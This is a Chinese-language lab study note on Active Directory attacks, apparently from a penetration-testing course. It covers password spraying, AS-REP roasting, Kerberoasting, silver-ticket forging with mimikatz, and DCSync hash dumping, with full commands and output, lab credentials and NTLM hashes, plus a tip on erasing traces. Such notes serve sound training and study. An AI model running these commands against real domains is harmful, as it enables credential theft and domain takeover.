# Windows Active Directory 驗證實作筆記

> [!abstract] 相關手法與主筆記快速連結
> - [[ad-password-spraying#💥 Active Directory 網域密碼噴灑攻擊 (ad-password-spraying)|網域密碼噴灑攻擊]]
> - [[as-rep-roasting#💥 域內 AS-REP Roasting 攻擊 (as-rep-roasting)|AS-REP Roasting 攻擊]]
> - [[kerberoasting#💥 域內 Kerberoasting 攻擊 (kerberoasting)|Kerberoasting 攻擊]]
> - [[silver-ticket#💥 Kerberos 白銀票據攻擊 (silver-ticket)|白銀票據 (Silver Ticket) 攻擊]]
> - [[dcsync#💥 網域控制器同步憑證導出 (dcsync)|網域控制器同步 (DCSync) 憑證導出]]
> - 前期列舉：[[Windows Active Directory 列舉|Windows Active Directory 列舉實作筆記]]、[[Windows 列舉|Windows 系統資訊與環境列舉]]

---

# 密碼攻擊

> [!tip] 延伸閱讀：[[ad-password-spraying#💥 Active Directory 網域密碼噴灑攻擊 (ad-password-spraying)|網域密碼噴灑攻擊]]
### 密碼政策
```powershell
net accounts
```
```powershell
PS C:\Users\jeff> net accounts
Force user logoff how long after time expires?:       Never
Minimum password age (days):                          1
Maximum password age (days):                          42
Minimum password length:                              7
Length of password history maintained:                24
Lockout threshold:                                    5
Lockout duration (minutes):                           30
Lockout observation window (minutes):                 30
Computer role:                                        WORKSTATION
The command completed successfully.
```
### Powershell 腳本
```powershell
$domainObj = [System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain()
$PDC = $domainObj.PdcRoleOwner.Name
$DN = ([adsi]'').distinguishedName
$LDAP = "LDAP://$PDC/$DN"
$direntry = New-Object System.DirectoryServices.DirectoryEntry($LDAP, "pete", "Nexus123!")
```
- 成功

    ```powershekll
    distinguishedName : {DC=corp,DC=com}
    Path              : LDAP://DC1.corp.com/DC=corp,DC=com
    ```
- 失敗

    ```powershell
    format-default : The following exception occurred while retrieving member "distinguishedName": "The user name or
    password is incorrect.
    "
        + CategoryInfo          : NotSpecified: (:) [format-default], ExtendedTypeSystemException
        + FullyQualifiedErrorId : CatchFromBaseGetMember,Microsoft.PowerShell.Commands.FormatDefaultCommand
    ```
- [Spray-Passwords.ps1](https://github.com/michele-dedonno/MDD-scripts/blob/master/Spray-Passwords.ps1)
    ```powershell
    .\Spray-Passwords.ps1 -Pass Nexus123! -Admin
    ```
	> 
    ```powershell
    PS C:\Tools> powershell -ep bypass
    ...

    PS C:\Tools> .\Spray-Passwords.ps1 -Pass Nexus123! -Admin
    WARNING: also targeting admin accounts.
    Performing brute force - press [q] to stop the process and print results...
    Guessed password for user: 'pete' = 'Nexus123!'
    Guessed password for user: 'jen' = 'Nexus123!'
    Users guessed are:
     'pete' with password: 'Nexus123!'
     'jen' with password: 'Nexus123!'
    ```
    > [!info]
    > - 自動從 AD 抓取 user
    > - `-Pass` 密碼 / `-File` 本地密碼清單 / `-Url` 遠端密碼清單
    > - `-Admin` 是否包含特權帳戶
    
- [DomainPasswordSpray.ps1](https://github.com/dafthack/DomainPasswordSpray)

### nxc
```bash
crackmapexec smb 192.168.50.75 -u users.txt -p 'Nexus123!' -d corp.com --continue-on-success
```

### [Kerbrute](https://github.com/ropnop/kerbrute)
```powershell
.\kerbrute_windows_amd64.exe passwordspray -d corp.com .\usernames.txt "Nexus123!"
```
```powershell
PS C:\Tools> type .\usernames.txt
pete
dave
jen

PS C:\Tools> .\kerbrute_windows_amd64.exe passwordspray -d corp.com .\usernames.txt "Nexus123!"

    __             __               __
   / /_____  _____/ /_  _______  __/ /____
  / //_/ _ \/ ___/ __ \/ ___/ / / / __/ _ \
 / ,< /  __/ /  / /_/ / /  / /_/ / /_/  __/
/_/|_|\___/_/  /_.___/_/   \__,_/\__/\___/

Version: v1.0.3 (9dad6e1) - 09/06/22 - Ronnie Flathers @ropnop

2022/09/06 20:30:48 >  Using KDC(s):
2022/09/06 20:30:48 >   dc1.corp.com:88
2022/09/06 20:30:48 >  [+] VALID LOGIN:  jen@corp.com:Nexus123!
2022/09/06 20:30:48 >  [+] VALID LOGIN:  pete@corp.com:Nexus123!
2022/09/06 20:30:48 >  Done! Tested 3 logins (2 successes) in 0.041 seconds
```

# AS-REP (Authentication Server Reply) Roasting

> [!tip] 延伸閱讀：[[as-rep-roasting#💥 域內 AS-REP Roasting 攻擊 (as-rep-roasting)|AS-REP Roasting 攻擊]]

- kerberos 驗證
    ```mermaid
    sequenceDiagram
        participant C as Client
        participant AS as KDC (Authentication Service)
        participant TGS as KDC (Ticket Granting Service)
        participant S as Service Server

        %% AS Exchange
        C->>AS: AS-REQ (username + encrypted timestamp)
        AS-->>C: AS-REP (TGT + Session Key)

        %% TGS Exchange
        C->>TGS: TGS-REQ (TGT + Authenticator + Service Name)
        TGS-->>C: TGS-REP (Service Ticket + Session Key)

        %% Service Authentication
        C->>S: AP-REQ (Service Ticket + Authenticator)
        S-->>C: AP-REP (optional, mutual auth)

    ```
> [!info]
> - AS-REQ裡面包含：
>     - 使用者帳號
>     - 用使用者密碼加密的時間戳（Pre-auth）
> - DC 會用該使用者的密碼去解密這個時間戳 ，如果解得開 → 代表密碼正確
> - Do not require Kerberos preauthentication 選項預設為關閉
> - 開啟 Do not require Kerberos preauthentication 選項 :
>     - Client 發送 AS-REQ (沒有任何加密 timestamp) ，DC 仍然會回 AS-REP
>     - 取得 AS-REP 後 ，可離線破解密碼

### 使用可驗證帳號查詢
```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ nxc smb 192.168.161.70                                                                                                 
SMB         192.168.161.70  445    DC1              [*] Windows Server 2022 Build 20348 x64 (name:DC1) (domain:corp.com) (signing:True) (SMBv1:None) (Null Auth:True) 
```
> [!info]
> - IP: 192.168.161.70
> - Hostname: DC1
> - Domain: corp.com
>
> ⮕ 192.168.161.70 為 Domain Controller
```bash
impacket-GetNPUsers -dc-ip 192.168.50.70 -request -outputfile hashes.asreproast corp.com/pete
```
```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ impacket-GetNPUsers -dc-ip 192.168.161.70  -request -outputfile hashes.asreproast corp.com/pete
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

Password:
Name  MemberOf                                  PasswordLastSet             LastLogon                   UAC      
----  ----------------------------------------  --------------------------  --------------------------  --------
dave  CN=Development Department,DC=corp,DC=com  2022-09-07 12:54:57.521205  2026-03-31 04:40:28.051572  0x410200 
jen   CN=Management Department,DC=corp,DC=com   2026-03-31 04:38:12.676572  2024-01-08 04:26:03.035484  0x410200 



$krb5asrep$23$dave@CORP.COM:50e0db82a771e4333482d0b730e9afd9$33ca3592459e2e0cf2f1fbd1958ffcc7839053ba144..................
$krb5asrep$23$jen@CORP.COM:038c9f0b828c7e7e987727ad88536f9f$95d459c1b47dd061cdf9f40f109c66948ff17d70ee89..................
```
> [!info]
> - `-dc-ip` 指定 Domain Controller
> - 使用 `corp.com/pete` 進行驗證 (需要密碼) ，查詢沒有 Pre-auth 的 domain user
> - 網域內 ，dave 及 jen 沒有 Pre-auth

### user 清單暴力查詢
```bash
impacket-GetNPUsers corp.com/ -dc-ip 192.168.161.70 -request -outputfile hashes.asreproast -usersfile user.txt -no-pass
```
> [!info]
> - 目標 domain : corp.com/ ("/" 一定要加)
> - 使用 `-usersfile` user 清單進行查詢
```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ impacket-GetNPUsers corp.com/ -dc-ip 192.168.161.70 -request -outputfile hashes.asreproast -usersfile user.txt -no-pass 
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

$krb5asrep$23$dave@CORP.COM:8b87cf967dd0d20ce7d6c621685409e1$4754586209c77e336625d4c7667b687b08342084e77a.........
[-] Kerberos SessionError: KDC_ERR_C_PRINCIPAL_UNKNOWN(Client not found in Kerberos database)
[-] Kerberos SessionError: KDC_ERR_C_PRINCIPAL_UNKNOWN(Client not found in Kerberos database)
[-] Kerberos SessionError: KDC_ERR_C_PRINCIPAL_UNKNOWN(Client not found in Kerberos database)
[-] Kerberos SessionError: KDC_ERR_C_PRINCIPAL_UNKNOWN(Client not found in Kerberos database)
[-] Kerberos SessionError: KDC_ERR_C_PRINCIPAL_UNKNOWN(Client not found in Kerberos database)

........

```

### [Rubeus](https://github.com/ghostpack/rubeus)
```bash
┌──(kali㉿kali)-[~/Downloads]
└─$ rubeus -h                                                          

> rubeus ~ Raw Kerberos interaction and abuses

/usr/share/windows-resources/rubeus
└── Rubeus.exe
```
```powershell
.\Rubeus.exe asreproast /nowrap
```
```powershell
PS C:\Tools> .\Rubeus.exe asreproast /nowrap

   ______        _
  (_____ \      | |
   _____) )_   _| |__  _____ _   _  ___
  |  __  /| | | |  _ \| ___ | | | |/___)
  | |  \ \| |_| | |_) ) ____| |_| |___ |
  |_|   |_|____/|____/|_____)____/(___/

  v2.1.2


[*] Action: AS-REP roasting

[*] Target Domain          : corp.com

[*] Searching path 'LDAP://DC1.corp.com/DC=corp,DC=com' for '(&(samAccountType=805306368)(userAccountControl:1.2.840.113556.1.4.803:=4194304))'
[*] SamAccountName         : dave
[*] DistinguishedName      : CN=dave,CN=Users,DC=corp,DC=com
[*] Using domain controller: DC1.corp.com (192.168.50.70)
[*] Building AS-REQ (w/o preauth) for: 'corp.com\dave'
[+] AS-REQ w/o preauth successful!
[*] AS-REP hash:

      $krb5asrep$dave@corp.com:AE43CA9011CC7E7B9E7F7E7279DD7F2E$7D4C59410DE2984EDF35053B7954E6DC9A0D16CB5BE8........
```

### Hashcat 破解
```bash
hashcat --help | grep -i "Kerberos"
```
```bash
kali@kali:~$ hashcat --help | grep -i "Kerberos"
  19600 | Kerberos 5, etype 17, TGS-REP                       | Network Protocol
  19800 | Kerberos 5, etype 17, Pre-Auth                      | Network Protocol
  19700 | Kerberos 5, etype 18, TGS-REP                       | Network Protocol
  19900 | Kerberos 5, etype 18, Pre-Auth                      | Network Protocol
   7500 | Kerberos 5, etype 23, AS-REQ Pre-Auth               | Network Protocol
  13100 | Kerberos 5, etype 23, TGS-REP                       | Network Protocol
  18200 | Kerberos 5, etype 23, AS-REP                        | Network Protocol
```
```bash!
sudo hashcat -m 18200 hashes.asreproast /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best66.rule --force
```

# Kerberoasting

> [!tip] 延伸閱讀：[[kerberoasting#💥 域內 Kerberoasting 攻擊 (kerberoasting)|Kerberoasting 攻擊]]
```mermaid
sequenceDiagram
    participant Attacker
    participant Client
    participant KDC as Domain Controller (KDC)
    participant Service

    %% Step 1: 取得有效帳密
    Attacker->>Client: 使用合法帳號登入 (低權限帳戶)

    %% Step 2: 請求 TGT
    Client->>KDC: AS-REQ (username)
    KDC-->>Client: AS-REP (TGT + Session Key)

    %% Step 3: 查詢 SPN
    Note over Client,KDC: 1. 查詢有 SPN 的帳號
    Client->>KDC: service accounts (SPN)

    %% Step 4: 請求服務票證 (核心)
    Note over Client,KDC: 2. 請求服務票證 (核心)
    Client->>KDC: TGS-REQ (SPN + TGT)
    KDC-->>Client: TGS-REP (Service Ticket)
    Note over KDC,Client: Ticket 使用 service account password hash 加密

    %% Step 5: 離線破解
    Note over Attacker: 3. 離線破解
    Client->>Attacker: 提取 TGS hash
    Attacker->>Attacker: 使用 Hashcat / John 爆破

    %% Step 6: 拿到明文密碼
    Note over Attacker,Service: 4. 拿到明文密碼
    Attacker->>Service: 使用破解後帳密登入
```
> [!info]
> - Client 需先進行驗證 (帳號/密碼) 取得 TGT (或使用 NTLM / Kerberos ticket)
> - 列舉哪些服務是以 Service account 運行 (具有SPN)
> - 透過 Client 向 KDC 請求服務票證 ，送出 TGS-REQ (SPN + TGT)
> - KDC 回覆 TGS-REP (Service Ticket) ，Service Ticket 以 Service account 密碼 Hash 加密
> - 破解 TGS Hash ，取得 Service account 密碼

### GetUserSPNs
- 列舉 SPN
    ```bash
    impacket-GetUserSPNs -dc-ip 192.168.161.70 corp.com/pete:'Nexus123!'
    ```
    >
    ```bash
    ┌──(kali㉿kali)-[~/Downloads]
    └─$ impacket-GetUserSPNs -dc-ip 192.168.161.70 corp.com/pete:'Nexus123!'               
    Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

    ServicePrincipalName    Name         MemberOf  PasswordLastSet             LastLogon                   Delegation    
    ----------------------  -----------  --------  --------------------------  --------------------------  -------------
    HTTP/web04.corp.com:80  iis_service            2022-09-07 08:38:43.411468  2023-03-01 06:40:02.088156  unconstrained
    ```
- TGS-REQ
    ```bash
    impacket-GetUserSPNs -dc-ip 192.168.161.70 -request -outputfile hashes.kerberoast corp.com/pete:'Nexus123!'
    ```
    >
    ```bash
    ┌──(kali㉿kali)-[~/Downloads]
    └─$ impacket-GetUserSPNs -dc-ip 192.168.161.70 -request -outputfile hashes.kerberoast corp.com/pete:'Nexus123!'
    Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

    ServicePrincipalName    Name         MemberOf  PasswordLastSet             LastLogon                   Delegation    
    ----------------------  -----------  --------  --------------------------  --------------------------  -------------
    HTTP/web04.corp.com:80  iis_service            2022-09-07 08:38:43.411468  2023-03-01 06:40:02.088156  unconstrained 



    [-] CCache file is not found. Skipping...
    ```
### [Rubeus](https://github.com/ghostpack/rubeus)

```powershell
.\Rubeus.exe kerberoast /outfile:hashes.kerberoast
```
```powershell
PS C:\Tools> .\Rubeus.exe kerberoast /outfile:hashes.kerberoast

______        _
(_____ \      | |
_____) )_   _| |__  _____ _   _  ___
|  __  /| | | |  _ \| ___ | | | |/___)
| |  \ \| |_| | |_) ) ____| |_| |___ |
|_|   |_|____/|____/|_____)____/(___/

v2.1.2


[*] Action: Kerberoasting

[*] NOTICE: AES hashes will be returned for AES-enabled accounts.
[*]         Use /ticket:X or /tgtdeleg to force RC4_HMAC for these accounts.

[*] Target Domain          : corp.com
[*] Searching path 'LDAP://DC1.corp.com/DC=corp,DC=com' for '(&(samAccountType=805306368)(servicePrincipalName=*)(!samAccountName=krbtgt)(!(UserAccountControl:1.2.840.113556.1.4.803:=2)))'

[*] Total kerberoastable users : 1
 


[*] SamAccountName         : iis_service
[*] DistinguishedName      : CN=iis_service,CN=Users,DC=corp,DC=com
[*] ServicePrincipalName   : HTTP/web04.corp.com:80
[*] PwdLastSet             : 9/7/2022 5:38:43 AM
[*] Supported ETypes       : RC4_HMAC_DEFAULT
[*] Hash written to C:\Tools\hashes.kerberoast
```

### Hashcat 破解
```bash
kali@kali:~$ cat hashes.kerberoast
$krb5tgs$23$*iis_service$corp.com$HTTP/web04.corp.com:80@corp.com*$940AD9DCF5DD5CD8E91A86D4BA0396DB$F57066A4F4F8FF5D70DF39B0C98ED7948A5DB08D689B92446E600B49FD502DEA39A8ED3B0B766E5CD40410464263557BC0E4025BFB92D89BA5C12C26C72232905DEC4D060D3C8988945419AB4A7E7ADEC407D22BF6871D...
...

kali@kali:~$ hashcat --help | grep -i "Kerberos"         
  19600 | Kerberos 5, etype 17, TGS-REP                       | Network Protocol
  19800 | Kerberos 5, etype 17, Pre-Auth                      | Network Protocol
  19700 | Kerberos 5, etype 18, TGS-REP                       | Network Protocol
  19900 | Kerberos 5, etype 18, Pre-Auth                      | Network Protocol
   7500 | Kerberos 5, etype 23, AS-REQ Pre-Auth               | Network Protocol
  13100 | Kerberos 5, etype 23, TGS-REP                       | Network Protocol
  18200 | Kerberos 5, etype 23, AS-REP                        | Network Protocol
```
```bash
sudo hashcat -m 13100 hashes.kerberoast /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best66.rule --force
```

### 其他用法

- 配合 AS-REP Roasting ，使用 user list 爆破

    > [!info]
    > 在沒有初始權限的情況下 ，使用 user list 爆破 ，取得初始權限 ，再橫向至 Service account , Service account 運行服務可能有更高的權限

    - Step 1 : AS-REP Roasting
    
        ```bash
        impacket-GetNPUsers corp.com/ -dc-ip 192.168.161.70 -request -outputfile hashes.asreproast -usersfile user.txt -no-pass
        ```
        >
        ```bash
        ┌──(kali㉿kali)-[~/Desktop]
        └─$ impacket-GetNPUsers corp.com/ -dc-ip 192.168.161.70 -request -outputfile hashes.asreproast -usersfile user.txt -no-pass 
        Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

        $krb5asrep$23$dave@CORP.COM:8b87cf967dd0d20ce7d6c621685409e1$4754586209c77e336625d4c7667b687b08342084e77a.........
        [-] Kerberos SessionError: KDC_ERR_C_PRINCIPAL_UNKNOWN(Client not found in Kerberos database)
        [-] Kerberos SessionError: KDC_ERR_C_PRINCIPAL_UNKNOWN(Client not found in Kerberos database)
        [-] Kerberos SessionError: KDC_ERR_C_PRINCIPAL_UNKNOWN(Client not found in Kerberos database)
        [-] Kerberos SessionError: KDC_ERR_C_PRINCIPAL_UNKNOWN(Client not found in Kerberos database)
        [-] Kerberos SessionError: KDC_ERR_C_PRINCIPAL_UNKNOWN(Client not found in Kerberos database)

        ........
        ```
    - Step 2 : 離線破解
    
        ```bash
        hashcat -m 18200 ......
        ```
        ⮕ 取得 username:Password
        
    - Step 3 : 用帳密登入 (拿 TGT)
    
        ```bash
        impacket-getTGT -dc-ip 192.168.161.70 corp.com/dave:Flowers1
        ```
        >
        ```bash
        ┌──(kali㉿kali)-[~/Downloads]
        └─$ impacket-getTGT -dc-ip 192.168.161.70 corp.com/dave:Flowers1   
        Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

        [*] Saving ticket in dave.ccache

        ```
    - Step 4 : Kerberoasting
        ```bash
        export KRB5CCNAME=dave.ccache
        ```
        >
        ```bash
        impacket-GetUserSPNs corp.com/ -dc-ip 192.168.161.70 -request -outputfile hashes.kerberoast -k -no-pass
        ```
        >
        ```bash
        ┌──(kali㉿kali)-[~/Downloads]
        └─$ export KRB5CCNAME=dave.ccache

        ┌──(kali㉿kali)-[~/Downloads]
        └─$ impacket-GetUserSPNs corp.com/ -dc-ip 192.168.161.70 -request -outputfile hashes.kerberoast -k -no-pass
        Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

        [*] Getting machine hostname
        ServicePrincipalName    Name         MemberOf  PasswordLastSet             LastLogon                   Delegation    
        ----------------------  -----------  --------  --------------------------  --------------------------  -------------
        HTTP/web04.corp.com:80  iis_service            2022-09-07 08:38:43.411468  2023-03-01 06:40:02.088156  unconstrained
        ```
        > [!info]
        > `-k` 使用 Kerberos (ccache)
        
    - Step 5 : 破解 Service account 密碼

- Targeted Kerberoasting (定向 Kerberoasting)

    - 正常 Kerberoasting : 找本來就有 SPN 的帳號 → 拿 TGS → 破解
    - 定向 Kerberoasting : 幫目標帳號加 SPN → 再去 roast
        > [!info]
        > - 條件 : 對目標有 GenericWrite 或 GenericAll 權限
        > - 使用情景 : 直接 reset 目標 password ，容易被偵查 → 幫目標加一個假的 SPN  → 再對他做 Kerberoasting → 破解目標的密碼
        > - 記得清除痕跡 ，把 SPN 刪掉
        
# Silver Tickets

> [!tip] 延伸閱讀：[[silver-ticket#💥 Kerberos 白銀票據攻擊 (silver-ticket)|白銀票據 (Silver Ticket) 攻擊]]
```mermaid
sequenceDiagram
    participant Attacker
    participant Service as Service Server (e.g. web04)
    participant DC as Domain Controller

    Note over Attacker: 已取得 Service Account 的 NTLM hash

    Attacker->>Attacker: 使用 Mimikatz 偽造 TGS (Silver Ticket)
    Note right of Attacker: kerberos::golden /service:http

    Attacker->>Service: 帶著偽造的 TGS 存取服務 (HTTP/SMB)
    
    Service-->>Service: 使用自身密碼驗證 TGS
    Note right of Service: 不會詢問 DC

    alt 驗證成功
        Service-->>Attacker: 回應資源 (例如 IIS / file share)
    else 驗證失敗
        Service-->>Attacker: Access Denied
    end

    Note over DC: 完全沒有參與驗證 (關鍵!)
```
> [!info]
> - 偽造 Service Ticket（TGS）來直接存取服務
> - 成功條件 : 目標服務不會向 DC 進行驗證（大多數服務不會驗證）
> - 需要的物件 : 
>     - Service Account 的 NTLM hash
>     - Domain SID
>     - 目標服務 SPN
> - 可以偽造 Domain Admins 權限（即便 Service Account 不是 Domain Admins 成員）
> - 偽造的權限只能去存取目標服務，無法直接控制主機(取決於服務本身的權限)
- 初始權限無法存取服務
	```powershell
	PS C:\Users\jeff> iwr -UseDefaultCredentials http://web04
	iwr :
	401 - Unauthorized: Access is denied due to invalid credentials.
	Server Error
	
	  401 - Unauthorized: Access is denied due to invalid credentials.
	  You do not have permission to view this directory or page using the credentials that you supplied.
	
	At line:1 char:1
	+ iwr -UseBasicParsing -UseDefaultCredentials http://web04
	+ ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
	    + CategoryInfo          : InvalidOperation: (System.Net.HttpWebRequest:HttpWebRequest) [Invoke-WebRequest], WebExc
	   eption
	    + FullyQualifiedErrorId : WebCmdletWebResponseException,Microsoft.PowerShell.Commands.InvokeWebRequestCommand
	```
- 取得Service Account 的 NTLM hash
	```powershell
	mimikatz # privilege::debug
	Privilege '20' OK
	
	mimikatz # sekurlsa::logonpasswords
	
	Authentication Id : 0 ; 1147751 (00000000:00118367)
	Session           : Service from 0
	User Name         : iis_service
	Domain            : CORP
	Logon Server      : DC1
	Logon Time        : 9/14/2022 4:52:14 AM
	SID               : S-1-5-21-1987370270-658905905-1781884369-1109
	        msv :
	         [00000003] Primary
	         * Username : iis_service
	         * Domain   : CORP
	         * NTLM     : 4d28cf5252d39971419580a51484ca09
	         * SHA1     : ad321732afe417ebbd24d5c098f986c07872f312
	         * DPAPI    : 1210259a27882fac52cf7c679ecf4443
	...
	```
- 取得- Domain SID
	```powershell
	PS C:\Users\jeff> whoami /user
	
	USER INFORMATION
	----------------
	
	User Name SID
	========= =============================================
	corp\jeff S-1-5-21-1987370270-658905905-1781884369-1105
	```
> [!info]
> - 完整 SID : S-1-5-21-XXXXX-XXXXX-XXXXX-<RID>
>     - Domain SID : S-1-5-21-XXXXX-XXXXX-XXXXX
>     - RID : User Id / Groups Id
> - `whoami /user` 可查詢 SID
- 生成 Silver Ticket
	```powershell
	kerberos::golden /sid:S-1-5-21-1987370270-658905905-1781884369 /domain:corp.com /ptt /target:web04.corp.com /service:http /rc4:4d28cf5252d39971419580a51484ca09 /user:jeffadmin
	```
	```powershell
	mimikatz # kerberos::golden /sid:S-1-5-21-1987370270-658905905-1781884369 /domain:corp.com /ptt /target:web04.corp.com /service:http /rc4:4d28cf5252d39971419580a51484ca09 /user:jeffadmin
	User      : jeffadmin
	Domain    : corp.com (CORP)
	SID       : S-1-5-21-1987370270-658905905-1781884369
	User Id   : 500
	Groups Id : *513 512 520 518 519
	ServiceKey: 4d28cf5252d39971419580a51484ca09 - rc4_hmac_nt
	Service   : http
	Target    : web04.corp.com
	Lifetime  : 9/14/2022 4:37:32 AM ; 9/11/2032 4:37:32 AM ; 9/11/2032 4:37:32 AM
	-> Ticket : ** Pass The Ticket **
	
	 * PAC generated
	 * PAC signed
	 * EncTicketPart generated
	 * EncTicketPart encrypted
	 * KrbCred generated
	
	Golden ticket for 'jeffadmin @ corp.com' successfully submitted for current session
	
	mimikatz # exit
	Bye!
	```
> [!info]
> - `/user:jeffadmin` 不一定要是真實存在的 user，可以是 fakeuser
> - 真正決定權限的是 User Id 及 Groups Id
>     - User Id : 500（Administrator）
>     - Groups Id : 
>     
>     | Groups Id | 群組名稱                    |
>     |:---------:| --------------------------- |
>     |    512    | Domain Admins 🔥            |
>     |    513    | Domain Users                |
>     |    518    | Schema Admins 🔥            |
>     |    519    | Enterprise Admins 🔥        |
>     |    520    | Group Policy Creator Owners |
>
> - `/id:500`、`/groups:513,512` 可以自己指定 User Id / Groups Id
> - 沒有指定 `/id`、`/groups` ，預設會給「管理員套餐」
> - Silver Tickets 只會作用在當前session

- 確認 Ticket
    
    ```powershell
    klist
    ```
    ```powershell
    PS C:\Tools> klist

    Current LogonId is 0:0xa04cc

    Cached Tickets: (1)

    #0>     Client: jeffadmin @ corp.com
            Server: http/web04.corp.com @ corp.com
            KerbTicket Encryption Type: RSADSI RC4-HMAC(NT)
            Ticket Flags 0x40a00000 -> forwardable renewable pre_authent
            Start Time: 9/14/2022 4:37:32 (local)
            End Time:   9/11/2032 4:37:32 (local)
            Renew Time: 9/11/2032 4:37:32 (local)
            Session Key Type: RSADSI RC4-HMAC(NT)
            Cache Flags: 0
            Kdc Called:
    ```
    
- 成功存取服務
	```
	PS C:\Tools> iwr -UseDefaultCredentials http://web04
	
	StatusCode        : 200
	StatusDescription : OK
	Content           : <!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Strict//EN"
	                    "http://www.w3.org/TR/xhtml1/DTD/xhtml1-strict.dtd">
	                    <html xmlns="http://www.w3.org/1999/xhtml">
	                    <head>
	
	........                       
	```

### 配合 Kerberoasting
- 將 Kerberoasting 破解出來的 Service account 明文密碼轉換為 ntlm hash
                        
    ```bash
    printf "Strawberry1" | iconv -t utf16le | openssl md4
    ```
    ```bash
    ┌──(kali㉿kali)-[~/Desktop]
    └─$ printf "Strawberry1" | iconv -t utf16le | openssl md4
    MD4(stdin)= 4d28cf5252d39971419580a51484ca09
    ```
- 查詢 domain sid
    ```bash
    impacket-lookupsid corp.com/dave:Flowers1@192.168.131.70
    ```
    ```bash
    ┌──(kali㉿kali)-[~/Desktop]
    └─$ impacket-lookupsid corp.com/dave:Flowers1@192.168.131.70
    Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies 

    [*] Brute forcing SIDs at 192.168.131.70
    [*] StringBinding ncacn_np:192.168.131.70[\pipe\lsarpc]
    [*] Domain SID is: S-1-5-21-1987370270-658905905-1781884369
    498: CORP\Enterprise Read-only Domain Controllers (SidTypeGroup)
    500: CORP\Administrator (SidTypeUser)
    501: CORP\Guest (SidTypeUser)
    502: CORP\krbtgt (SidTypeUser)
    512: CORP\Domain Admins (SidTypeGroup)
    513: CORP\Domain Users (SidTypeGroup)
    ........
    ```

# 網域控制器同步

> [!tip] 延伸閱讀：[[dcsync#💥 網域控制器同步憑證導出 (dcsync)|網域控制器同步 (DCSync) 憑證導出]]
> [!info]
> 需要有 Domain Admins 權限
### secretsdump
```bash
impacket-secretsdump -just-dc-user dave corp.com/jeffadmin:"BrouhahaTungPerorateBroom2023\!"@192.168.50.70
```
> [!info]
> - `-just-dc-user` 目標 domain user
> - `jeffadmin` 必須屬於 Domain Admins 群組
> - `192.168.50.70` Domain Controller IP，向 DC 取得同步
> - `-hashes LMHASH:NTHASH` 可以使用 NTLM hashes
```bash
kali@kali:~$ impacket-secretsdump -just-dc-user dave corp.com/jeffadmin:"BrouhahaTungPerorateBroom2023\!"@192.168.50.70
Impacket v0.10.0 - Copyright 2022 SecureAuth Corporation

[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
dave:1103:aad3b435b51404eeaad3b435b51404ee:08d7a47a6f9f66b97b1bae4178747494:::
[*] Kerberos keys grabbed
dave:aes256-cts-hmac-sha1-96:4d8d35c33875a543e3afa94974d738474a203cd74919173fd2a64570c51b1389
dave:aes128-cts-hmac-sha1-96:f94890e59afc170fd34cfbd7456d122b
dave:des-cbc-md5:1a329b4338bfa215
[*] Cleaning up...
```
### mimikaz                     
> [!info]
> 需要先以 Domain Admins 群組成員登入
                        
```powershell
lsadump::dcsync /user:corp\dave
```
```powershell
mimikatz # lsadump::dcsync /user:corp\dave
[DC] 'corp.com' will be the domain
[DC] 'DC1.corp.com' will be the DC server
[DC] 'corp\dave' will be the user account
[rpc] Service  : ldap
[rpc] AuthnSvc : GSS_NEGOTIATE (9)

Object RDN           : dave

** SAM ACCOUNT **

SAM Username         : dave
Account Type         : 30000000 ( USER_OBJECT )
User Account Control : 00410200 ( NORMAL_ACCOUNT DONT_EXPIRE_PASSWD DONT_REQUIRE_PREAUTH )
Account expiration   :
Password last change : 9/7/2022 9:54:57 AM
Object Security ID   : S-1-5-21-1987370270-658905905-1781884369-1103
Object Relative ID   : 1103

Credentials:
    Hash NTLM: 08d7a47a6f9f66b97b1bae4178747494
    ntlm- 0: 08d7a47a6f9f66b97b1bae4178747494
    ntlm- 1: a11e808659d5ec5b6c4f43c1e5a0972d
    lm  - 0: 45bc7d437911303a42e764eaf8fda43e
    lm  - 1: fdd7d20efbcaf626bd2ccedd49d9512d
...
```
```powershell
mimikatz # lsadump::dcsync /user:corp\Administrator
...
Credentials:
  Hash NTLM: 2892d26cdf84d7a70e2eb3b9f05c425e
...
```
### hashcat
```bash
hashcat -m 1000 hashes.dcsync /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule --force
```
                        
# Lab
### VM Group 2
```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ impacket-GetNPUsers -dc-ip 192.168.131.70 -request -outputfile hashes.asreproast corp.com/pete:'Nexus123!'
Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies 

Name  MemberOf                                  PasswordLastSet             LastLogon                   UAC      
----  ----------------------------------------  --------------------------  --------------------------  --------
mike                                            2026-04-04 16:56:02.217344  2026-04-04 17:16:45.982962  0x400200 
dave  CN=Development Department,DC=corp,DC=com  2026-04-04 16:56:01.373586  2026-04-04 17:43:28.654841  0x410200 



/usr/share/doc/python3-impacket/examples/GetNPUsers.py:165: DeprecationWarning: datetime.datetime.utcnow() is deprecated and scheduled for removal in a future version. Use timezone-aware objects to represent datetimes in UTC: datetime.datetime.now(datetime.UTC).
  now = datetime.datetime.utcnow() + datetime.timedelta(days=1)
